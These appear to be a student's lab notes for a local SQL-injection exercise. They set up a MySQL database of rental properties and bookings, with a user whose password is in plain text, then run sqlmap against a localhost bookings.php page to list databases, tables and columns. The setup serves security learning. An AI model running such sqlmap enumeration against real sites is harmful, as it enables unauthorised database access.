sudo su
systemctl start mysql
mysql
select user from mysql.user;
CREATE USER 'shuhan'@'localhost' IDENTIFIED BY 'shs123';
SHOW DATABASES;
CREATE DATABASE sqli_pr;
SHOW DATABASES;
USE sqli_pr;
-------------------------
CREATE TABLE properties (
    id INT AUTO_INCREMENT PRIMARY KEY,
    title VARCHAR(100),
    location VARCHAR(100),
    bedrooms INT,
    owner_id INT
);
--------------------------------
CREATE TABLE bookings (
    id INT AUTO_INCREMENT PRIMARY KEY,
    property_id INT,
    user_id INT,
    start_date DATE,
    end_date DATE,
    status VARCHAR(20)
);
----------------------------------
SHOW TABLES;
--------------------------
INSERT INTO properties
(title, location, bedrooms, owner_id)

VALUES
('Family Apartment', 'Dhaka', 3, 1),
('Luxury Flat', 'Mirpur', 4, 2),
('Bachelor Room', 'Uttara', 1, 3);
-------------------------------
INSERT INTO bookings
(property_id, user_id, start_date, end_date, status)

VALUES
(1, 101, '2026-06-01', '2026-06-10', 'Confirmed'),
(2, 102, '2026-06-15', '2026-06-20', 'Pending');
---------------------------------------------------
SELECT * FROM properties;
SELECT * FROM bookings;
--------------------------
GRANT ALL PRIVILEGES
ON sqli_pr.*
TO 'shuhan'@'localhost';
FLUSH PRIVILEGES;
---------------------------
EXIT;
***************************************
mkdir pr
cd pr
mousepad db.php
mousepad properties.php
mousepad bookings.php
***************************************
+++++++++++++++++++++++++++++++++++++++
sudo su
sqlmap 
sqlmap -u http://localhost/Rental/pr/bookings.php?id=1 --dbs --batch
sqlmap -u http://localhost/Rental/pr/bookings.php?id=1 -D sqli_pr --table --batch
sqlmap -u http://localhost/Rental/pr/bookings.php?id=1 -D sqli_pr -T bookings --columns --batch 
+++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++
